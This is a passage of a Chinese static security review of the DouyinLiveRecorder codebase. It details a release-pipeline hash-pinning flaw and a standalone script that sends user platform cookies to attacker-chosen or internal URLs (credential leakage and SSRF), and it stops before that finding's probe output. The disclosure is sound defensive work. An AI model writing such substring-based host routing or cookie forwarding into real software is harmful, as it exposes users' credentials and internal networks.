# DouyinLiveRecorder 全仓静态代码审查报告（2027-01-01）

> 审查执行时间：2027-01-01 10:46 ~ 11:55（本机时钟，Windows 10/11 x64，本机 venv Python 3.15.3）
> 审查对象工作区：`D:/DouyinLiveRecorder`，分支 `main`，HEAD = `534c951`（`534c95118d5e2619143322a701320530830e34ed`）
> **声明：本次审查全程只读，未修改、未创建、未删除任何源文件；本报告是仓库内本次审查新增的唯一文件。**
> 报告落盘路径说明：按仓库既有惯例（此前 24 份 `CODE_REVIEW_*.md` 历史报告均位于 `docs/worklog/`）放置于 `docs/worklog/`；用户指定文件名 `CODE_REVIEW_2027-01-01.md`，当日无同名文件，无需 `_2` 后缀。
> 凭据说明：正文与探针输出中出现的 `SECRET_*`、`SuperSecretPass123`、`GOOGLE_SECRET` 等字样全部为审查过程中临时构造的**合成测试标记值**，仓库基线配置与代码中未发现真实用户凭据外泄。

---

## 1. 审查概述与背景

### 1.1 触发背景

用户要求对当前工作区根目录下的全部源代码执行一次全面、系统的静态代码审查，**仅分析并记录发现，严禁修改任何源文件**。审查范围覆盖 Python、JavaScript、Rust、Shell、VBS 及配置/CI 文件，排除第三方依赖与构建产物目录（`node_modules`、`vendor`、`.venv`/`venv`、`dist`、`build`、`out`、`coverage*`、`.git`）以及锁文件与压缩产物。审查维度为代码质量、潜在缺陷、安全漏洞、逻辑错误与死代码；同类问题归类合并并举例，避免逐条重复罗列。输出要求逐文件记录问题（路径、行号/范围、类型、严重度、修复建议），并包含概述背景、范围方法、按严重度分组清单、详细说明与影响分析、结合成本与风险的优先级建议、总结与可执行后续行动项。

DouyinLiveRecorder 是支持 51+ 平台的直播录制工具（`pyproject.toml` 版本 4.9.0），提供 CLI（`main.py`）、PySide6 GUI（`gui.py` / `src/gui_qt/`）、Web 面板（`web.py` + Starlette + `web/`）三入口，另有独立单文件发行副本（`scripts/douyin_live_recorder_standalone.py`）、PyO3 Rust 加速扩展（`rust/src/lib.rs` → `src/_dlr_core`）和 Node.js 签名脚本（`src/javascript/`）。其核心安全边界集中在六处：**出站凭据（Cookie/签名头/代理口令/邮箱授权码）不越权外带且不落明文日志**、**选源/解析/下载 SSRF 与内网隔离**、**Web 面板鉴权、会话与 `'***'` 掩码写侧防线**、**发布路径运行时二进制钉定与在线来源层（SEV-10）有效性**、**删除守卫/启动清理/停录工具不误删不误杀**、**门禁与回归锁不假绿**。本报告重点核验这些防线的真实代码行为，而非仅核对注释承诺。

### 1.2 本轮最重要的背景事实（决定了多数发现的成因）

以下事实先于逐文件结论成立（实测时刻 2027-01-01 10:46–10:48，取数命令见 §8.3）：

| 事实 | 实测读数 | 判据 / 命令 |
| --- | --- | --- |
| HEAD / 分支 | `534c951` / `main` | `git rev-parse --short HEAD`、`git rev-parse --abbrev-ref HEAD` |
| 工作区起始状态 | 干净：未提交改动 0、未跟踪文件 0、缺失跟踪文件 0 | `git status --porcelain`（0 行）；`review_scope.py` 基线 `dirty_files=0` |
| 冲突块与 Python 语法 | HEAD 与工作区冲突块均 0；263 个 `.py` 全部 `ast.parse` 成功，broken 0，重复顶层定义 0 | `git grep -c '^<<<<<<< ' HEAD`（rc=1 无命中）；`repo_review_snapshot.py snapshot` |
| 上轮报告后变更 | 上轮报告（`CODE_REVIEW_2026-12-26.md`，基准 `faad46f`）之后**仅有 1 个提交 `534c951`**，改动 84 个文件（+2377/-664），新增 `tests/test_review_20261226_regressions.py`（211 行） | `git log --oneline faad46f..HEAD`、`git diff --stat faad46f..HEAD` |
| `534c951` 提交说明与实际范围的张力 | 提交标题为 `fix(security): 整改代码审查轻微项 L-01~L-06`，说明正文列 4 项；但实际同时修复了 S-01、M-02、M-03、M-05、M-16 主窗口侧、M-18、M-20 弹幕部分、M-22 字符串字面量、M-23 等大量严重/中等项——**说明未如实反映整改覆盖面，且部分修复只覆盖了主路径而漏掉孪生/旁路/派生场景** | 提交说明、`tests/test_review_20261226_regressions.py:2` 文件头及 §7.1 逐项核对 |
| 存量回归锁的运行读数 | `test_review_20261226_regressions.py` + `test_agent_hook_guard.py` 共 **100 passed, rc=0**；另有测试代理对 `test_test_hygiene.py` + `test_ci_frontend_registration.py` + `test_ci_pytest_env_parity.py` 实跑 **674 passed, rc=0** | 主控以 `-B -p no:cacheprovider --no-cov` 定点实跑（不写覆盖率与缓存） |
| 静态门禁现状 | ruff format/check、mypy 四趟（native/linux/win32/py3.15）、ty、check_annotations、compile_po --check、check_version、check_runtime_pins、skill 一致性、sync_metadata --check、pytest `--collect-only`（6694 tests）全 rc=0；**`basedpyright` 报 `0 errors, 0 warnings` 却退 rc=3** | 逐条重定向取真实退出码（§2.2/§2.3）；rc=3 根因见 M-16 |
| 本轮审查方式 | 15 个只读分区代理 + 1 份共享简报（16 条带出处白名单）；主控对所有 S/M 候选断言独立 Read 源码或内存/MockTransport/TestClient/AST 探针复跑 | 15 区全部交回覆盖确认；中间与收尾 sha256 基线复核均 0 漂移 |

### 1.3 本轮结论摘要

| 严重程度 | 数量（同族合并后） | 分布概要 |
| --- | ---: | --- |
| 严重（S） | **2** | 发布构建链钉定/adopt 失效（S-01）；独立发行副本首请求 Cookie 外带与内网 SSRF（S-02） |
| 中等（M） | **54** | 凭据/脱敏与输入边界 8（M-01~08）、Web 安全会话与资源 8（M-09~16）、发布/CI/门禁脚本 10（M-17~26）、配置/录制/选源 10（M-27~36）、平台边界与 Rust 差分 5（M-37~41）、守卫/VBS/测试锁/仓库跟踪 5（M-42~46）、桌面 GUI 5（M-47~51）、独立副本凭据防线差分 3（M-52~54） |
| 轻微（L，按族合并） | **12 个族**（覆盖约 67 处具体位置/子项） | 结构度量、共享引用与缓存、死代码与过期注释、解析小边界、契约/超时细节、安装下载残余边界、Web/前端/GUI/Rust-JS/CI/测试卫生小项 |
| 合计 | **68 项**（其中 S+M 共 56 项逐条给出主控复核实测） | 另在 §7.2 列出 20 余项子代理断言被主控推翻、降级、部分修正或按出处豁免（不静默删除） |

**总体判断**：工程基础面依然扎实——ruff / mypy（双平台 + py3.15）/ ty 全绿，依赖声明 17/17 一致、JS 签名脚本字节钉定 5/5 匹配、`proto` 与存根字段集合对账一致、前端 15 处 `innerHTML` 赋值逐处核证 0 漏转义、`shell=True`/`pickle`/`yaml.load` 生产代码 0 处、Web 非幂等请求有 Origin/`Sec-Fetch-Site` 防线、`config.ini` 基线敏感键全空、删除守卫对大小写/通配 `logs*`/`-LiteralPath`/`git clean` 等常见形态拦截有效。上轮 `faad46f → 534c951` 的整改确实落地了大量修复（详见 §7.1 对全部 32 项的逐条状态核对与表后精确统计）。

但本轮暴露出一个比单点缺陷更值得警惕的模式：**整改与防线的「派生面漏同步、注释承诺与实现漂移、锁断言只测 happy-path 形变」**：
1. **发布链表面全绿实则 `adopt` 失效**：`build-release.yml` 在调 `--pin-source adopt` 的同时把 `--emit-env` 导出的整张静态表经 `DLR_RUNTIME_SHA256` 注入，被 `build_exe` 当作「人工钉死值」跳过全部在线 adopt；Linux 直链却继续换新月末标签 URL，形成「下载新 URL、判据旧哈希」的确定性失配（S-01）。此问题不会被任何本地静态门禁发现。
2. **同一修复在主路径生效、旁路/副本/锁漏同步**：主线 S-01 修了 5 个平台与 `async_req` 入口，独立副本却保留可被子串正则触发的 Cookie 外带+内网请求（S-02）；GUI 主窗口 `main_window.py` 补了 `"reload"` 裁决，高级设置弹窗 `settings_dialog.py` 漏补（M-47）；Tars 负长度修复改了 Python `_tars.py` 却未同步 Rust `lib.rs`（M-40）；`X-Api-Key` 剥头与 ICO 零负载校验都修了，但对应新回归锁存在断言恒真或只测一个子句的假绿（M-45）。
3. **防线守门员自身存在假绿与退化盲区**：本地补充门禁 `basedpyright` 因配置混入非法 `"license"` 键返回 `rc=3` 而同源锁测试全绿（M-16）；`sync_metadata.py --check` 注释承诺比对依赖集合却只比版本（M-19）；`check_annotations.py` 对 JS 正则字面量与 HTML 字符串中的 `<!--` 可判「只改注释等价」放行真实逻辑改动（M-24）；CI warnings 闸门只 tee stdout 漏掉 stderr 告警（M-23）。

---

## 2. 审查范围与方法

### 2.1 范围（实测时刻 2027-01-01 10:46:52）

`repo_review_snapshot.py snapshot` 与 `review_scope.py --root .` 的全量读数及本轮处置方式如下：

| 区域 | 跟踪文件数 | 行数 | 本轮审查方式 |
| --- | ---: | ---: | --- |
| 根目录（快照口径） | 26 | 17,613 | 非文档/锁源码逐行精读（`main.py` 5,906 行等），文档与 `coverage.json` 等排除正文 |
| `src/` 顶层 | 43 | 28,791 | 全部 `.py` / `.pyi` 逐行精读（按职责分 P03/P04/P05/P07/P08/P09/P10/P11 等区） |
| `src/gui_qt/` | 17 | 4,994 | 逐行精读（P11） |
| `src/platforms/` | 8 | 1,717 | 逐行精读（P04/P12） |
| `src/proto/` | 4 | 745 | 精读 `.proto`/`.pyi` 与结构；`douyin_pb2.py` 仅核同步性，并与运行期 `DESCRIPTOR` 反射对账（47 个 message 字段/字段号 0 差） |
| `src/javascript/` | 5 | 1,936 | 4 个手写 JS 精读（P12）；`crypto-js.min.js` 仅核 SHA256（匹配），正文排除 |
| `web/` | 4 | 3,326 | `app.js`/`index.html`/`motion.js`/`style.css` 逐行精读（P06） |
| `scripts/` | 18 | 8,602 | 全部 `.py`/`.sh`/`.json` 逐行精读（P02/P13/P14） |
| `.github/` | 13（快照口径） | 2,603 | 5 个 workflow、1 个 composite action、6 个 ISSUE_TEMPLATE 逐行精读（P14）；`PULL_REQUEST_TEMPLATE.md` 按文档排除 |
| `rust/` | 4（含 `Cargo.lock`） | 1,756 | `src/lib.rs`、`Cargo.toml`、`rust-toolchain.toml` 逐行精读（P12）；`Cargo.lock` 按用户「排除锁文件」排除 |
| `config/` | 2 | 188 | 逐行精读并核对凭据脱敏与 git 跟踪状态（P14，另发现 `URL_config.ini` 被跟踪，见 M-46） |
| `Dockerfile` / `docker-compose.yaml` / ignore / attributes / pre-commit / `pyproject.toml` / `requirements.txt` 等 | 含于上述根区 | — | 逐行精读 + 同源对账（P02/P14） |
| `tests/`（含 `tests/frontend/`） | 162 个 `.py` + 4 个 `.mjs` + `tests/golden/` 1 个 JSON | 74,798（`tests/` 快照行数） | 162 个 `.py` 全量 AST/模式扫描；4 个 `.mjs` 全量正则扫描；`conftest.py`、`test_test_hygiene.py`、CI 登记锁等关键基础设施逐行精读（P15，约 3,500 行）；`golden` JSON 仅作结构抽样（1142 行数据文件） |
| `docs/`、`CODE_WIKI*`、`README*` | 47 + 根 `.md` | 34,907+ | 仅历史遗留项核对、README 停止录制承诺与 `sync_metadata` 同源检查，不评文档正文质量 |
| `.agents/`、`i18n/` | 108 / 5 | 13,783 / 5,859 | 仅加载审查流程与白名单（`.agents` 不评正文）；`i18n/` 做四语键集合（各 913 键，差集 0）、空译文（0）与占位符一致性（当前 0 差）对账 |
| `typings/` | 0 | 0 | 实测目录不存在（Glob 无命中；`pyproject` 排除列表中的历史保留项） |

**逐行精读核心源/配置范围**：**132 个非测试源/配置文件，共 67,209 行**（不含 `src/spider.py` 分两段拼接重复，两段为 L1–L3650 与 L3651–L7269 无缝覆盖全 7,269 行；`crypto-js.min.js` 按哈希核对、压缩正文排除；`Cargo.lock` 按锁文件排除），外加 `tests/` 专项逐行精读约 3,500 行（§6 逐文件索引覆盖全部 132 个源文件及所有有发现的测试/配置文件）。

**排除项与理由**（与简报及用户指令一致）：
- 第三方依赖与虚拟环境：`.venv/`、`venv/`、`node_modules/`、`vendor/`、`site-packages`。
- 构建/压缩与运行期产物：`build/`、`dist/`、`out/`、`coverage*`、`DouyinLiveRecorder.egg-info/`（仅做版本/依赖 `Requires-Dist` 对账，不评正文）、`.git/`、`node/`、`ffmpeg/`、`downloads/`、`recordings/`、`logs/`、`backup_config/`。
- 锁文件与二进制/派生物：`uv.lock`、`rust/Cargo.lock`（用户明确排除锁文件；`uv.lock` 仅被主控只读解析以核 `sync_metadata` 盲区）、`*.pyd`（仅作运行期只读对照探针，并在 §2.4 披露其编译时间）、`*.ico`、`*.pdb`、`*.mo`（经 `compile_po.py --check` 字节核对）、`.coverage`。
- 第三方压缩与生成物正文：`src/javascript/crypto-js.min.js`（已核 SHA256 匹配）、`src/proto/douyin_pb2.py` 第 18 行超长序列化描述符字面量（已用 `DESCRIPTOR` 反射完整覆盖其内容）。
- 工具与文档目录正文：`.workbuddy/`（gitignored 元数据目录）、`.zcode/config.json`（工具本地配置）、`docs/**` 与 `*.md` 正文（仅同源与遗留核对）。

### 2.2 方法

1. **基线与只读自证**：审查开始时运行 `review_scope.py --root .`（基线 JSON 写 `%TEMP%`）与 `repo_review_snapshot.py snapshot`（`manifest.json` 479 个跟踪文件 sha256、`facts.json` 落 `%TEMP%`，脚本拒绝写仓库）。第一波代理后、全部代理后及定稿时三次 `--check`/`verify` 复核。
2. **统一简报与白名单**：`%TEMP%/review-brief-2027-01-01.md` 固定了只读硬约束、已实证仓库状态、16 条带仓内出处的刻意设计白名单、选源/ffmpeg/SEV-10 领域硬约束、严重度定义（S=进程崩溃/数据损坏/凭据泄露/安全防线失效/功能完全不可用；M=特定条件行为错误/资源持续增长/防线可绕过/维护误导或悬空引用；L=可读性/命名/日志噪声/备案）与回传格式。
3. **分区逐行精读（15 个只读代理，分三波并发派发）**：每区约 3.3k–7.7k 行（P01–P14 共 14 个源/配置区覆盖 132 文件 67,209 行，P15 为 `tests/` 专项）。简报明令禁止 `import main`（原因见 §2.4），要求逐文件 `Read` 读满、行号取自 Read 左侧行号、最多回传 20 条、必须交「覆盖确认 + 卫生扫描判据与命中数（0 也写）」。15 个分区代理全部完成，无未覆盖分区。
4. **结构 AST 预扫**（`ast_probe.py` 全量 263 个 `.py`）：判据阈值为——超长函数 ≥200 行、深嵌套 ≥6 层、多形参 ≥9 个、未入 `with` 的 `open()`（按父节点链判 `ast.withitem`，不按 dump 子串）、子进程调用无 `timeout=` 关键字、异常处理器体仅 `pass`（按 ±4 行是否有归因注释分档）、重复顶层定义、未用 import 候选（近似，需排除测试 patch 导出）、危险原语 `eval`/`exec`。
5. **横向高危模式与同源性对账**：全仓 Grep 覆盖 `shell=True`、`eval(`/`exec(`、`pickle`/`yaml.load`、`verify=False`/`CERT_NONE`、裸 `except:`、`innerHTML`、`asyncio.Lock`、`threading.Lock`（跨 `await` 核查）、`os._exit`/`sys.exit`、硬编码凭据正则、`${{ github.event/inputs }}` 脚本注入面、`importorskip` 是否带 `exc_type=ImportError`、`patch.dict(os.environ)`。同源对账包括：`pyproject.toml` ↔ `requirements.txt`（17/17 包名一致）、5 个 JS 文件 SHA256 ↔ `_JS_SHA256_EXPECTED`（5/5 一致）、`.gitignore`/`.dockerignore` ↔ `PROTECTED_RUNTIME_DIRS` 与 `config` 凭据规则、`.proto` ↔ `.pyi` ↔ `DESCRIPTOR`、四语 i18n 键与占位符、`Cargo.toml`/`rust-toolchain.toml` ↔ `pyproject.toml` 版本与 `src/_dlr_core.pyi` 14 个函数签名（0 差）。
6. **只读静态门禁逐条实跑**（一律重定向到 `%TEMP%` 日志后取真实 `rc=$?`，不用管道后的 `$?`；Python 统一 `-B` 与 `PYTHONDONTWRITEBYTECODE=1`；ruff 加 `--no-cache`；mypy 指定 `--cache-dir` 在 `%TEMP%`；pytest 加 `-p no:cacheprovider --no-cov` 并把 `COVERAGE_FILE` 指到 `%TEMP%`）：
   - `ruff format --check . --no-cache`、`ruff check --select E9,F821,F811,I . --no-cache`
   - `mypy --cache-dir <TEMP>`（本机）、`--platform linux`、`--platform win32`、`--python-version 3.15`（范围均取 `pyproject.toml [tool.mypy].files`，不带路径覆盖）
   - `ty check`（其配置解析面钉死 3.14 / win32）、`basedpyright`（另做去 `"license"` 键的对照实验）
   - `pytest --collect-only -q -p no:cacheprovider --no-cov`
   - `scripts/check_annotations.py`（另测 `--root <不存在路径>` 验证 fail-closed 退 2）、`compile_po.py --check`、`check_version.py`、`check_runtime_pins.py`、`check_skill_agents_consistency.py`、`sync_metadata.py --check`、`check_workflow_constants.py`
   - 定点 pytest（非全量）：`test_review_20261226_regressions.py` + `test_agent_hook_guard.py`（100 passed）；P15 定点跑 `test_test_hygiene.py` + `test_ci_frontend_registration.py` + `test_ci_pytest_env_parity.py`（674 passed）。
   - **刻意未运行 `python scripts/run_gates.py`**：实读 `scripts/run_gates.py:701-709` 发现其主回路全绿后会调用 `gate_pytest_warnings_summary()` 直接执行全量 `python -m pytest -q`（无 `--no-cov`/`-p no:cacheprovider`），违反只读审查禁跑全量测试与禁产 `.coverage`/`.pytest_cache` 的边界。改为按 AGENTS 门禁清单逐条跑 `--check` 静态项。
7. **主控独立复核（硬规则）**：所有进入 §3/§4 的 S（2/2）与 M（54/54）均由主控亲自 Read 对应源码行段，并进一步用内存探针独立复跑关键判据（40+ 个主控探针脚本/片段，全部位于 `%TEMP%`，带 `sys.modules['main']` 安全桩或 AST 单函数提取、网络 MockTransport/打桩与禁外网 socket 守卫、临时 INI/zip/tar 文件隔离）。被推翻、降级、部分修正或命中有出处豁免的候选写入 §7.2。

### 2.3 工具版本口径（本地实测，未联网核对 CI 运行环境）

| 工具 | 本机 `.venv` 实测版本 | `ci.yml` consts 钉定值 | 差异说明与门禁结果 |
| --- | --- | --- | --- |
| Python（venv 解释器） | **3.15.3** | `python_min=3.14` / `python_latest=3.15`（mypy `python_version=3.14`） | mypy/ty 均按 `python_version = "3.14"` 裁决；mypy 另跑 `--python-version 3.15` 通过 |
| ruff | **0.17.8** | **0.17.6** | 本地高于 CI 补丁版；`ruff format --check` 与 `ruff check` 均 rc=0 |
| mypy | **2.5.0** | **2.4.1** | 本地高于 CI 次版本；mypy 四趟（native/linux/win32/py3.15）均 rc=0（上轮 M-19 已不复现） |
| ty | **1.5.0** | **1.2.0**（`ty_version`，CI `typecheck` job 运行） | 本地高于 CI 次版本；`ty check` rc=0（AGENTS 指出 ty 对解析不出 import 为硬错误，CI 在装齐依赖的 job 跑，本地已装齐依赖） |
| pytest / pytest-cov | **9.2.0** | **9.2.0** | 版本一致；`--collect-only` 6694 tests，rc=0 |
| basedpyright | **1.40.2**（based on pyright 1.1.414） | CI 不跑（AGENTS 定为本地补充门禁） | 报 `0 errors, 0 warnings` 但因 `"license"` 未识别配置项退 **rc=3**（M-16） |
| uvicorn（运行期） | **0.58.0** | requirements 下限约束（动态装） | P06 与主控均只读其 `capture_signals`/`_wait_tasks_to_complete` 源码核验信号与停机行为 |
| Node.js | 本机已安装（P06 实测 Node 22 可用于前端 vm 测试） | CI `node_version`（AGENTS 记 24.22.2 / 26.14.0 双线） | 未对前端 `.mjs` 测试做完整运行轮（仅做模式扫描与 P06 对 `esc()`/`saveConfig` 的 Node vm 内存测试） |

按 AGENTS「格式化命令」约定：**上述本地工具版本（ruff 0.17.8 / mypy 2.5.0 / ty 1.5.0）与 `ci.yml` consts 不同值，本报告相关门禁结论属本地口径，未经 CI 同版本验证**；主控未为凑版本而修改 workflow 常量或批量重装 venv。`.pre-commit-config.yaml:36` 的 `ruff-pre-commit` rev 为 `v0.17.6`，与 `ci.yml` const `0.17.6` 当前一致（但与本地 venv 已漂移，且无门禁锁定三面一致，见 L-11）。

### 2.4 覆盖边界与诚实声明

- **为什么严禁并避免 `import main`**：主控在跑只读 `pytest --collect-only`（收集闸门所需）时已实证其模块导入副作用——进程日志输出 `正在清理所有 ffmpeg 进程... 所有 ffmpeg 进程清理完成`（`main.py:644` atexit 与顶层逻辑）。因此主控和代理验证 `main.py` 内部函数时，统一采用 **AST 提取目标函数源码在受控命名空间执行** 或 **`sys.modules['main']` 预置安全桩**，不触发真实 `main.py` 顶层代码。`--collect-only` 触发的日志清理只涉及 gitignored `logs/` 运行期目录，未触碰任何跟踪源文件。
- **本机 Rust 扩展 `.pyd` 早于源码编译（环境产物陈旧，非源码缺陷）**：`src/_dlr_core.pyd` 为未跟踪构建产物（已 gitignore），实测编译于 2026-12-20，早于 `534c951`（2026-12-27 00:49 +0800）对 `lib.rs` 的改动。主控用 `git diff faad46f..534c951 -- rust/src/lib.rs` 逐 hunk 核对，确认该提交只改了 `rstr_re`/`RSTR_RE_CACHE`（`Arc` 缓存）与 `clean_name` 的 `trim_matches(py_isspace)`，**未改** `TarsReader::skip_inner`、`is_valid_ipv6`、`is_same_probe_scope`、`host_in_platform_list`——因此本报告针对后几者引用的 `.pyd` 运行读数与当前 `lib.rs` 源码一致（且均同时附了 `lib.rs` 源码行实证）。副作用是：**本机当前直接运行 Python 时，`clean_name`（`trim_matches(py_isspace)`）和 `rstr_re` 实际执行的是旧 `.pyd` 逻辑而非 `lib.rs` 源码**（Python 侧优先加载 `_dlr_core_mod`），需用户在普通终端执行 `maturin develop --release` 重编同步（只读审查不执行编译）。
- **未逐行精读的正文**：`tests/` 中非关键基础设施的测试正文（162 个 `.py` 中除 P15 精读文件外均以 AST/正则模式扫描覆盖，命中处抽读核实；P03 另抽读了 `tests/test_spider.py:630-716`）、`docs/**` 与根 `*.md` 正文、`.agents/**` 正文、`i18n/` 翻译正文（已做全量键集合与占位符对账）、`crypto-js.min.js` 压缩正文、`Cargo.lock`/`uv.lock` 锁文件正文（`uv.lock` 仅解析根包字段做依赖对账）。
- **Docker / GitHub 发布 / 真机环境未实跑**：`docker-compose` bind mount 属主问题（M-22）依据 Docker daemon 对缺失宿主机目录以 `root:root` 创建的既定语义与源码静态推演，未在真 Linux Docker daemon 实跑；`release-guard` 删除 Release（M-26）依据 GitHub Actions `if: always()`/`needs` 语义与 workflow 源码推演，未调用 `gh`；外部网络可达性（如 SOOP 端点是否支持 HTTPS）未发真实请求验证，相应条目已明确区分「代码事实已实证」与「线上行为待真机确认」。
- **缓存零写入自证**：仓库根目录原有 `.coverage`、`.mypy_cache`、`.pytest_cache`、`.ruff_cache` 四个 gitignored 缓存路径，实测其 mtime 分别为 `00:18:23`、`23:33:30`、`23:46:59`、`23:15:26`，均早于本轮审查起始时刻（10:45），本轮命令未修改它们。

---

## 3. 严重问题（S 组，共 2 项，均经主控独立复跑）

### S-01 发布链 CI 把整张静态钉定表作为 `DLR_RUNTIME_SHA256` 注入，`--pin-source adopt` 被完全中和且 Linux 出现「在线新 URL + 静态旧哈希」错配

- **位置**：
  - `build_exe.py:830-851`（`_env_pins` 把分列形态中当前平台的 `{"ffmpeg": ..., "node": ...}` 展平进 `injected_pins`）、`build_exe.py:854-863`（`_pinned_slots` 调 `_apply_online_pin_source(merged, fixed_slots=set(injected_pins))`）
  - `build_exe.py:1740-1749`（`if slot in fixed: ... continue`，跳过 `:1789` 的 `merged[slot] = online`）
  - `build_exe.py:2088-2107`（`_ffmpeg_source_url` 在 `PIN_SOURCE_ADOPT` 且 linux monthly 类型时无视 `fixed`，直接用 `_online_pin("ffmpeg")` 解析出的新 `_MONTHLY_RESOLVED` URL 返回）
  - `build_exe.py:1800-1803`（下载判据优先取 `pins.get(slot)` 而非文件名键 `pins.get(dest.name)`）
  - `scripts/check_runtime_pins.py:333`（`print(json.dumps(table, ...))`：`--emit-env` 导出整张 `_PINNED_RUNTIME_SHA256` 静态表）
  - `.github/workflows/build-release.yml:169`（`pins=$(python scripts/check_runtime_pins.py --emit-env)` 写入 `runtime_pins` 输出）、`:414-415` 与 `:420,424`（Build 步骤同时设 `DLR_RUNTIME_SHA256: ${{ needs.prepare.outputs.runtime_pins }}` 并运行 `build_exe.py ... --pin-source adopt`）
- **类型 / 严重度**：逻辑错误 + 发布供应链防线失效 / **严重**
- **证据与主控复核**：
  1. 主控在子进程真实运行 `check_runtime_pins.py --emit-env`（rc=0，输出整张 JSON 表），将该 JSON 原样设为 `os.environ["DLR_RUNTIME_SHA256"]`，在内存中把 `pin_source_mode()` 桩为 `PIN_SOURCE_ADOPT`、`runtime_slot_key` 桩为 `linux-x64`、`_online_pin` 桩为返回新哈希 `'b'*64`、`_pin_source_is_adoptable` 桩为 True、`_MONTHLY_RESOLVED` 预置新月末标签（`autobuild-2099-01-01`）直链，调用真实 `_pinned_slots()` 与 `_ffmpeg_source_url()`。实测输出：
     ```
     linux-x64: static=1baa4ab43583 online=bbbbbbbbbbbb got_pin=1baa4ab43583
     pin_decision=DLR_RUNTIME_SHA256（人工注入，在线值不覆盖）
     ffmpeg 下载采用在线解析直链（autobuild-2099-01-01，最新月末构建...）
     download URL: https://github.com/BtbN/FFmpeg-Builds/releases/download/autobuild-2099-01-01/linux-new.tar.xz
     URL/HASH PAIR MISMATCH: url_is_new=True hash_is_old=True
     ```
     对 `windows-x64` 同样实测 `got_pin == static`（`b9bbbb3acece`）而非在线新值——**所有槽位 `adopt` 100% 不生效**，但日志仍打印「`--pin-source adopt` 运行」，极具迷惑性。
  2. **与 `AGENTS.md` 及自身注释直接矛盾**：`AGENTS.md`「依赖管理」明确规定「发布路径 `--pin-source adopt` 下……上游版本/哈希漂移无需人工改 `_PINNED_RUNTIME_SHA256`」「需要逐字节复现时用 `DLR_RUNTIME_SHA256` 注入目标槽位——注入值优先于在线值」，即 `DLR_RUNTIME_SHA256` 被设计为**按需锁定部分槽位**的覆盖通道；而 `build-release.yml` 把它当成「镜像内置表」全量透传，导致每个槽位都变成 `fixed_slots`（`build_exe.py:724` 注释自己写明「想跟随上游就别注入该槽，注入了就按注入值判定」）。`build-release.yml:40,160` 注释仍声称 adopt 动态提供当日判据，承诺落空。
  3. **下载 URL 与判据哈希失配**：Linux `_ffmpeg_source_url()`（`build_exe.py:2084-2085` 注释刚写「判据是本次解析标签的 digest、下载却走内置直链 = 恒失配的假红」）只检查了 `mode == ADOPT` 和 `resolved` 非空就返回在线新标签直链，不管 `ffmpeg` 槽的哈希是否已被 `fixed` 锁住为旧静态值。只要上游月末标签与内置静态表（当前 2026-11-30 代次）不一致，Linux 发布构建下载新月末 tar.xz 后按旧静态 SHA256 校验，**在 `_download_file`（`build_exe.py:1838`）必抛 `SystemExit` SHA256 失配，直接阻断发版**；Windows gyan 滚动 zip 与 Node 新 LTS 上游漂移时虽 URL 走滚动别名/旧版本直链差异，也因 adopt 失效而退回旧内置版本或发生滚动产物哈希失配。
  4. **同函数附带子缺陷（文件名注入被在线覆盖且被忽略）**：主控另测 `DLR_RUNTIME_SHA256='{"node-v99.0.0-win-x64.zip": "d"*64}'` 在 `adopt` 下，`_pinned_slots()` 结果 `pins["node"]` 被在线值覆盖为 `'e'*64`（因 `slot in fixed` 只查 `'node' in fixed` 不查文件名键），且 `_download_file` 在 `:1801` 先取 `pins.get("node")` 使 `dest.name` 分支永远轮不到——`_env_pins` 注释 `:829` 声称支持的「形态③按下载文件名注入」在 `adopt` 下既不优先也常被忽略。
- **影响**：发布流水线最关键的「跟随上游官方版本并自动更新判据」机制在 CI 真实参数组合下**从未按设计工作**；一旦上游正常滚动（gyan 滚动构建、BtbN 新月末标签、Node 新 LTS），发布构建会因「URL 用新、哈希用旧」确定性 SHA256 失败而中断，迫使维护者紧急改表或绕过 `--require-pinned`/`adopt`，破坏 SEV-10 发布纪律。本地 `run_gates.py` 与静态 `check_runtime_pins.py` 全部检查不到这一跨文件接线问题。
- **修复建议**：
  1. 区分「CI 镜像静态表透传」与「人工显式锁定」：发布 workflow 在 `--pin-source adopt` 路径下**不要注入全表 `DLR_RUNTIME_SHA256`**（`build_exe.py` 内置表本身就是 off 档回退基线，无需经 env 再注一遍；若保留防篡改回灌目的，应改用独立 env 名如 `DLR_RUNTIME_PIN_BASELINE` 并明确其不进入 `fixed_slots`），仅当操作者显式要求复现构建时才通过单独输入注入目标槽位。
  2. 在 `_apply_online_pin_source` 或 `_ffmpeg_source_url` 加互斥断言：禁止出现「某槽哈希采用静态回退值、而下载 URL 却采用在线新解析标签」的组合；若 `slot in fixed`，`_ffmpeg_source_url` 必须同步回退静态表对应 URL（整对自洽回退）。
  3. 修 `_env_pins`/`_pinned_slots` 对文件名键注入的支持（映射回所属 `slot` 纳入 `fixed_slots` 或使 `_download_file` 在文件名键显式注入时优先采用），并补 CI 端到端参数组合回归锁（用 `DLR_RUNTIME_SHA256=整表` + `adopt` 的桩测试，断言 adopt 能更新非锁定槽、URL 与哈希始终同源配对）。
- **修复成本**：中。
- **处置状态（2027-01-01）**：未修（只读审查）；可复跑判据见 §8.3-1。

### S-02 独立发行副本未回灌首请求 S-01 防线：子串正则平台路由 + 入口无内网闸 + 携 Cookie 请求原始 URL，致凭据外泄与内网 SSRF

- **位置**：
  - `scripts/douyin_live_recorder_standalone.py:1309-1315`（`PLATFORM_RULES` 正则，如 `r"huya\.com"`、`r"douyu\.com"`、`r"live\.bilibili\.com"`）
  - `scripts/douyin_live_recorder_standalone.py:1317-1334`（`platform_of` 与 `dispatch` 用 `re.search(pattern, url, re.I)` 对**整条 URL** 做正则搜索，不取 hostname 判白名单）
  - `scripts/douyin_live_recorder_standalone.py:2284-2285`（`record_once` 调用 `dispatch(url, proxy=..., cookies=self.st.cookies.get(platform_of(url), ""))`——先按 `platform_of(url)` 从配置 Cookie 表取用户真实平台 Cookie 再传入解析器）
  - `scripts/douyin_live_recorder_standalone.py:1031-1045`（`resolve_huya` 在 `if cookies:` 时 `headers["Cookie"] = cookies` 后直接 `_fetch_html(url, headers=headers, ...)` 请求原始 `url`，不校验 host 是否为 `huya.com`）
  - `scripts/douyin_live_recorder_standalone.py:258-275` 与 `:301-319`（`http_request` 与 `http_probe` 入口直接 `urllib.request.Request(url, ...)` → `_build_opener(proxy).open(req, ...)`，AST 核实两者函数体内**均未调用** `_untrusted_stream_target_reason`；`_build_opener` 只挂了 urllib 重定向后的 `_HopGuardRedirectHandler`，管不到首次请求目标本身）
- **类型 / 严重度**：安全（凭据外泄 + SSRF）/ **严重**
- **证据与主控复核**：主控内联探针（设置禁外网 socket 守卫，monkeypatch `sa.http_request` 仅记录入参）实测：
